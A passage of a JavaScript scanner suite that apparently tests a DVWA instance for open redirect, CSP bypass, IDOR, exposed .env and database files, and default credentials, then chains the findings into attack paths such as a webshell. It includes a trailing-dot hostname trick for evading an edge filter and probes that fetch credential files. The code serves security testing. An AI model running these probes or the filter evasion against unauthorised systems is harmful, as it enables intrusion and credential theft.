            status: 'proven', severity: 'Med',
            title: 'Predictable session identifiers',
            endpoint: abs(ctx, paths.weakId),
            note: sequential ? 'session IDs increment by one per request' : 'session IDs are Unix timestamps',
            evidence: { values, sequential, timestampLike },
            chain: ['predictable session → session prediction'],
          });
        }
        return ctx.report({
          status: 'not-vulnerable', severity: 'Med', title: 'Predictable session identifiers',
          note: values.length ? 'IDs are not sequential or timestamp-shaped in this sample' : 'no dvwaSession value observed',
          evidence: { values },
        });
      },
    },
    {
      id: 'open-redirect',
      title: 'Open HTTP redirect',
      severity: 'Med',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const probe = await ladderProbe(ctx, {
          className: 'redirect',
          base: '',
          build: (payload) => `${paths.redirectSource}?redirect=${encodeURIComponent(payload)}`,
          hit: (res) => {
            if (res.status < 300 || res.status >= 400) return null;
            if (/example\.org/i.test(res.location || '')) return { location: res.location };
            return null;
          },
        });
        if (probe.status === 'proven') {
          return ctx.report({
            status: 'proven', severity: 'Med',
            title: 'Open redirect (external Location)',
            endpoint: probe.res.url, param: 'redirect', payload: probe.rung.wrap(''),
            note: `rung "${probe.rung.id}" produced a 302 to an off-site host`,
            evidence: { status: probe.res.status, location: probe.found.location },
            chain: ['open redirect → oauth token theft', 'open redirect → phishing'],
          });
        }
        if (probe.status === 'blocked') {
          return ctx.report({ status: 'blocked', severity: 'Med', title: 'Open HTTP redirect', param: 'redirect', note: blockedNote(ctx, probe, 'redirect') });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'Med', title: 'Open HTTP redirect', note: 'redirect target rejected or forced same-host' });
      },
    },
    {
      id: 'csp',
      title: 'CSP bypass / missing policy',
      severity: 'Low',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const remote = 'https://pastebin.com./raw/nx' + ctx.marker('csp');
        /* Note the trailing dot: `pastebin.com.` is the same host to a browser
           (FQDN root) but not to the edge filter's string match, which is why
           this reaches the page while the plain URL is blocked. */
        const res = await ctx.postForm(paths.csp, { include: remote });
        if (!res.ok) return ctx.report({ status: 'error', note: res.error });
        if (res.waf.blocked) return ctx.report({ status: 'blocked', severity: 'Low', title: 'CSP bypass / missing policy', note: 'request blocked by the edge filter' });
        const policy = res.headers['content-security-policy'] || '';
        const included = (res.body || '').includes(remote);
        const allowlisted = /script-src[^;]*pastebin\.com|script-src[^;]*\*/i.test(policy);
        if (included && (!policy || allowlisted)) {
          return ctx.report({
            status: 'proven',
            severity: 'Low',
            title: policy ? 'CSP bypass — allowlisted user-content host' : 'No CSP — arbitrary script inclusion',
            endpoint: res.url,
            param: 'include',
            payload: remote,
            note: policy
              ? 'the page emits a script tag for an attacker-chosen URL and the policy allows user-content hosts (pastebin.com); the trailing dot in the host survives the edge filter'
              : 'the page emits a script tag for an attacker-chosen URL and sends no CSP header at all',
            evidence: { csp: policy || 'absent', included, allowlisted, wafBypass: 'host trailing dot' },
            chain: ['csp bypass → stored script execution'],
          });
        }
        return ctx.report({
          status: 'not-vulnerable', severity: 'Low', title: 'CSP bypass / missing policy',
          note: policy ? 'policy present and does not allow the included origin, or the URL was not reflected' : 'include parameter not reflected',
          evidence: { csp: policy || 'absent', included },
        });
      },
    },
    {
      id: 'auth-bypass',
      title: 'Authorization bypass (IDOR on user data)',
      severity: 'High',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const seen = [];
        for (const id of ['1', '2', '3']) {
          const res = await ctx.get(`${paths.authBypass}?user_id=${id}`);
          if (!res.ok) continue;
          if (res.waf.blocked) return ctx.report({ status: 'blocked', severity: 'High', title: 'Authorization bypass (IDOR on user data)', note: 'request blocked by the edge filter' });
          let json = null;
          try { json = JSON.parse(res.body); } catch (_) { /* not json */ }
          if (json) seen.push({ id, keys: Object.keys(json).slice(0, 8), sample: JSON.stringify(json).slice(0, 160) });
        }
        if (seen.length >= 2) {
          return ctx.report({
            status: 'proven', severity: 'High',
            title: 'Authorization bypass — user records readable by ID',
            endpoint: abs(ctx, paths.authBypass), param: 'user_id',
            note: `${seen.length} user records returned to the low-privileged session without an ownership check`,
            evidence: { records: seen },
            chain: ['idor → mass data exposure'],
          });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'Authorization bypass (IDOR on user data)', note: 'endpoint absent or returned no records' });
      },
    },
    {
      id: 'api-exposure',
      title: 'API user records',
      severity: 'Med',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const res = await ctx.get(paths.api);
        if (!res.ok) return ctx.report({ status: 'error', note: res.error });
        if (res.waf.blocked) return ctx.report({ status: 'blocked', severity: 'Med', title: 'API user records', note: 'request blocked by the edge filter' });
        let json = null;
        try { json = JSON.parse(res.body); } catch (_) { /* not json */ }
        if (res.status === 200 && json && (json.username || json.email || json.id)) {
          return ctx.report({
            status: 'proven', severity: 'Med',
            title: 'API returns user records without authorization',
            endpoint: res.url,
            note: 'unauthenticated-by-role API call returned a user object',
            evidence: { status: res.status, keys: Object.keys(json).slice(0, 10), sample: JSON.stringify(json).slice(0, 200) },
          });
        }
        return ctx.report({
          status: 'not-vulnerable', severity: 'Med', title: 'API user records',
          note: res.status === 404 ? 'API module not present at the expected path' : `status ${res.status}, no user object`,
        });
      },
    },
    {
      id: 'exposed-files',
      title: 'Exposed sensitive files',
      severity: 'High',
      async run(ctx) {
        const candidates = [
          ['/.git/HEAD', /ref:\s+refs\//],
          ['/.env', /APP_KEY|DB_PASSWORD|DB_/],
          ['/phpinfo.php', /phpinfo\(\)/i],
          ['/server-status', /Apache Server Status/i],
          ['/config/config.inc.php.bak', /db_password|db_user/i],
          ['/database/dvwa.db', /SQLite format/i],
          ['/robots.txt', /Disallow|User-agent/i],
          ['/.DS_Store', /Bud1/],
        ];
        const hits = [];
        for (const [p, re] of candidates) {
          const res = await ctx.get(p);
          if (!res.ok || res.waf.blocked) continue;
          if (res.status === 200 && re.test(res.body || '')) hits.push({ path: p, status: res.status, size: (res.body || '').length });
        }
        if (!hits.length) return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'Exposed sensitive files', note: 'none of the default paths returned content' });
        const serious = hits.filter((h) => !/robots\.txt/.test(h.path));
        return ctx.report({
          status: 'proven',
          severity: serious.some((h) => /\.env|\.db|config/i.test(h.path)) ? 'High' : 'Low',
          title: `Exposed files (${hits.length})`,
          endpoint: `${abs(ctx, hits[0].path)}`,
          note: hits.map((h) => h.path).join(', '),
          evidence: { hits },
          chain: ['.env → credential access', '.git → source disclosure'],
        });
      },
    },
    {
      id: 'security-headers',
      title: 'Security headers',
      severity: 'Low',
      async run(ctx) {
        const res = await ctx.get(ctx.preflight.paths.index);
        const h = res.headers || {};
        const checks = {
          'strict-transport-security': Boolean(h['strict-transport-security']),
          'content-security-policy': Boolean(h['content-security-policy']),
          'x-frame-options': Boolean(h['x-frame-options']),
          'x-content-type-options': Boolean(h['x-content-type-options']),
          'referrer-policy': Boolean(h['referrer-policy']),
          'permissions-policy': Boolean(h['permissions-policy']),
        };
        const missing = Object.entries(checks).filter(([, present]) => !present).map(([name]) => name);
        if (!missing.length) return ctx.report({ status: 'not-vulnerable', severity: 'Low', title: 'Security headers', note: 'all six headers present' });
        return ctx.report({
          status: 'proven', severity: 'Low',
          title: `Missing security headers (${missing.length})`,
          endpoint: abs(ctx, '/'),
          note: missing.join(', '),
          evidence: { missing, present: Object.entries(checks).filter(([, p]) => p).map(([n]) => n) },
        });
      },
    },
    {
      id: 'cookie-flags',
      title: 'Session cookie flags',
      severity: 'Low',
      async run(ctx) {
        const res = await ctx.get(ctx.preflight.paths.index);
        const seen = ctx.session.rawSetCookie || [];
        let sessionLine = seen.find((line) => /PHPSESSID=/i.test(line)) || '';
        if (!sessionLine) {
          /* The session cookie is issued at login; if this jar was pre-seeded
             with --cookie, ask the login page for a fresh one to read flags. */
          const fresh = await ctx.request(ctx.preflight.paths.login, { method: 'GET', noCookie: true });
          sessionLine = (fresh.setCookie || []).find((line) => /PHPSESSID=/i.test(line)) || (fresh.setCookie || [])[0] || '';
        }
        void res;
        if (!sessionLine) return ctx.report({ status: 'not-vulnerable', severity: 'Low', title: 'Session cookie flags', note: 'no session cookie issued on this response' });
        const flags = {
          httpOnly: /HttpOnly/i.test(sessionLine),
          secure: /;\s*Secure/i.test(sessionLine),
          sameSite: (/SameSite=([A-Za-z]+)/i.exec(sessionLine) || [])[1] || '',
        };
        const weak = !flags.httpOnly || !flags.secure || !flags.sameSite;
        return ctx.report({
          status: weak ? 'proven' : 'not-vulnerable',
          severity: 'Low',
          title: weak ? 'Session cookie without full hardening' : 'Session cookie flags',
          endpoint: abs(ctx, '/'),
          note: [`httpOnly=${flags.httpOnly}`, `secure=${flags.secure}`, `sameSite=${flags.sameSite || 'absent'}`].join(', '),
          evidence: { cookie: sessionLine.replace(/=[^;]+/, '=…'), flags },
        });
      },
    },
    {
      id: 'default-creds',
      title: 'Default credentials',
      severity: 'High',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const creds = ctx.preflight.creds;
        const fresh = new Session({ target: ctx.target, maxRequests: 6 });
        const loginPage = await fresh.get(paths.login);
        const token = Session.token(loginPage.body, 'user_token');
        await fresh.postForm(paths.login, { username: creds.username, password: creds.password, Login: 'Login', ...(token ? { user_token: token } : {}) });
        const home = await fresh.get(paths.index);
        if (/logout/i.test(home.body || '')) {
          return ctx.report({
            status: 'proven', severity: 'High',
            title: 'Default credentials accepted',
            endpoint: abs(ctx, paths.login),
            payload: `${creds.username}:${creds.password}`,
            note: 'the DVWA default account authenticates; change it before exposing the host',
            evidence: { credential: `${creds.username}:${creds.password}` },
            chain: ['default creds → admin panel'],
          });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'Default credentials', note: 'default pair rejected' });
      },
    },
  ],

  chains(results) {
    const byId = Object.fromEntries(results.map((r) => [r.id, r]));
    const proven = (id) => byId[id] && byId[id].status === 'proven';
    const out = [];
    if (proven('file-upload-rce')) {
      out.push({
        name: 'Webshell',
        impact: 'Critical',
        steps: ['unrestricted upload', 'PHP executes in /hackable/uploads', 'write/execute arbitrary commands'],
      });
    }
    if (proven('csrf') && proven('default-creds')) {
      out.push({ name: 'Account takeover', impact: 'High', steps: ['default creds → session', 'CSRF password change → lockout of the owner'] });
    }
    if (proven('open-redirect') && proven('xss-reflected')) {
      out.push({ name: 'Credential phishing chain', impact: 'High', steps: ['open redirect → trusted-domain lure', 'reflected XSS → same-origin script'] });
    }
    if (proven('weak-session-ids')) {
      out.push({ name: 'Session prediction', impact: 'Med', steps: ['predictable ID', 'enumerate neighbouring sessions'] });
    }
    const blocked = results.filter((r) => r.status === 'blocked').map((r) => r.id);
    if (blocked.length) {
      out.push({
        name: 'Coverage gap',
        impact: 'Info',
        steps: [`edge filter blocked: ${blocked.join(', ')}`, 're-test from an allowlisted source or via an internal vector'],
      });
    }
    return out;
  },
};

module.exports = suite;